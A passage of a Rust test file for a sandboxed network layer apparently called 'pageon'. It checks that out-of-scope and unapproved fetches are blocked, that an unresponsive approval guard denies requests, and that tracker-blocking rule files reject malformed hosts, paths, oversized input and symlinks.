                assert!(!stale.respond(Verdict::Allow));
                assert!(current.respond(Verdict::Ask));
                drop(next());
                assert!(next().respond(Verdict::Allow));
            });
            assert!(matches!(env.fetch(&get), Err(NetError::Blocked(_))));
            assert!(matches!(env.fetch(&get), Err(NetError::Blocked(_))));
            assert!(network.log().exchanges.is_empty());
            assert_eq!(env.fetch(&get).unwrap().status, 200);
            worker.join().unwrap();
        })
        .unwrap();
    assert_eq!(network.log().exchanges.len(), 1);
}

#[test]
fn unavailable_host_guard_cannot_escalate_or_expand_scope() {
    use pageon_env::{NetError, Request};
    use std::time::Duration;
    let url = "https://shop.test/";
    let network = pageon::Recording::new(Replay::new(site(vec![html(url, "ok")])));
    let (guard, requests) = pageon::guard_channel(Duration::from_secs(5));
    let config = pageon::Config::new()
        .origin(url)
        .guard("exit 1")
        .host_guard(guard)
        .approver(|_| true);
    config
        .run_on(&network, |env| {
            assert!(matches!(
                env.fetch(&Request::get("https://outside.test/")),
                Err(NetError::Blocked(_))
            ));
            assert!(requests.try_recv().is_err());
            drop(requests);
            let Err(NetError::Blocked(reason)) = env.fetch(&Request::get(url)) else {
                panic!("disconnected guard must deny");
            };
            assert!(reason.contains("no timely decision"), "{reason}");
        })
        .unwrap();
    assert!(network.log().exchanges.is_empty());
}

#[test]
#[allow(clippy::disallowed_methods)]
fn payload_alone_interrupts_a_waiting_host_guard() {
    use pageon_env::{Env, NetError, PayloadBudget, Request};
    use std::time::{Duration, Instant};
    let (guard, requests) = pageon::guard_channel(Duration::from_secs(5));
    let budget = PayloadBudget::new(0);
    let stream = budget.clone();
    let worker = std::thread::spawn(move || {
        let prompt = requests.recv_timeout(Duration::from_secs(2)).unwrap();
        assert!(!stream.reserve(1));
        prompt
    });
    let policy = Policy::new(Replay::new(site(vec![]))).guard(guard);
    let start = Instant::now();
    let (result, _) = budget.scope(|| policy.fetch(&Request::get("https://shop.test/")));
    assert!(matches!(result, Err(NetError::Blocked(_))));
    assert!(start.elapsed() < Duration::from_secs(2));
    assert!(!worker.join().unwrap().respond(Verdict::Allow));
}

#[test]
fn request_rules_match_serialized_destinations() {
    let rules =
        pageon::RequestRules::parse(include_bytes!("fixtures/rules/checkout.json")).unwrap();
    let cases: Vec<serde_json::Value> =
        serde_json::from_str(include_str!("fixtures/rules/cases.json")).unwrap();
    for case in cases {
        let url = url::Url::parse(case["url"].as_str().unwrap()).unwrap();
        assert_eq!(
            serde_json::json!(rules.match_index(&url)),
            case["match"],
            "{case}"
        );
    }
    for raw in [
        "file://tracker.example/path",
        "data:text/plain,tracker.example",
        "ftp://tracker.example/",
        "https://tracker.example../",
    ] {
        assert_eq!(rules.match_index(&url::Url::parse(raw).unwrap()), None);
    }
    assert!(!format!("{rules:?}").contains("tracker"));
}

#[test]
fn invalid_request_packs_are_rejected_as_a_unit() {
    use pageon::RequestRules;
    for rule in [
        r#"{"host":"tracker.example","host":"other.example"}"#,
        r#"{"host":"tracker.example","path":null}"#,
        r#"{"host":"tracker.example","allow":true}"#,
        r#"{"host":"tracker.example","path":"/path?PRIVATE"}"#,
        r#"{"host":"tracker.example","path":"/x/../y"}"#,
        r#"{"host":"tracker.example","path":"/%2e/path"}"#,
        r#"{"host":"tracker.example","path":"bad"}"#,
        r#"{"host":"ok.example"}"#,
        r#"["tracker.example","/"]"#,
    ] {
        let pack = format!(r#"{{"version":1,"rules":[{{"host":"ok.example"}},{rule}]}}"#);
        let error = RequestRules::parse(pack.as_bytes()).unwrap_err();
        assert!(!error.to_string().contains("PRIVATE"));
    }
    for host in [
        "*.example",
        "a..example",
        "BAD.example",
        "host.",
        "-a",
        "foo:80",
        "a@b",
        "127.1",
        "1.2.3.4",
        "::1",
        "é.test",
        "bad_",
    ] {
        let pack = serde_json::json!({"version":1,"rules":[{"host":host}]});
        assert!(
            RequestRules::parse(pack.to_string().as_bytes()).is_err(),
            "{host}"
        );
    }
    for bad in [
        r#"{"version":1,"version":1,"rules":[]}"#,
        r#"{"version":2,"rules":[]}"#,
        r#"[1,[]]"#,
        r#"{"version":1,"rules":[],"unknown":true}"#,
    ] {
        assert!(RequestRules::parse(bad.as_bytes()).is_err());
    }
    assert!(RequestRules::parse(&[0xff]).is_err());
    let mut pack = br#"{"version":1,"rules":[]}"#.to_vec();
    pack.resize(1 << 20, b' ');
    assert!(RequestRules::parse(&pack).is_ok());
    pack.push(b' ');
    assert!(RequestRules::parse(&pack).is_err());
    let mut list = Vec::new();
    for i in 0..=4096 {
        list.push(serde_json::json!({"host":format!("h{i}.example")}));
        if i >= 4095 {
            let bytes = serde_json::to_vec(&serde_json::json!({"version":1,"rules":list})).unwrap();
            assert_eq!(RequestRules::parse(&bytes).is_ok(), i == 4095);
        }
    }
}

#[test]
fn rule_loading_is_bounded_and_pins_the_original_file() {
    use pageon::RequestRules;
    let dir = std::env::temp_dir().join(format!("pageon-rules-{}", std::process::id()));
    std::fs::create_dir(&dir).unwrap();
    let path = dir.join("rules.json");
    std::fs::write(&path, include_bytes!("fixtures/rules/checkout.json")).unwrap();
    let rules = RequestRules::load(&path).unwrap();
    std::fs::write(&path, vec![b' '; (1 << 20) + 1]).unwrap();
    assert_eq!(
        RequestRules::load(&path).unwrap_err(),
        "request rules exceed 1 MiB"
    );
    assert_eq!(
        rules.match_index(&url::Url::parse("https://shop.example/ads.js").unwrap()),
        Some(1)
    );
    assert!(RequestRules::load(&dir).is_err());
    #[cfg(unix)]
    {
        let link = dir.join("link");
        std::os::unix::fs::symlink(&path, &link).unwrap();
        assert_eq!(
            RequestRules::load(&link).unwrap_err(),
            "cannot open request rules"
        );
        assert!(RequestRules::load("/dev/null").is_err());
    }
    std::fs::remove_dir_all(dir).unwrap();
}
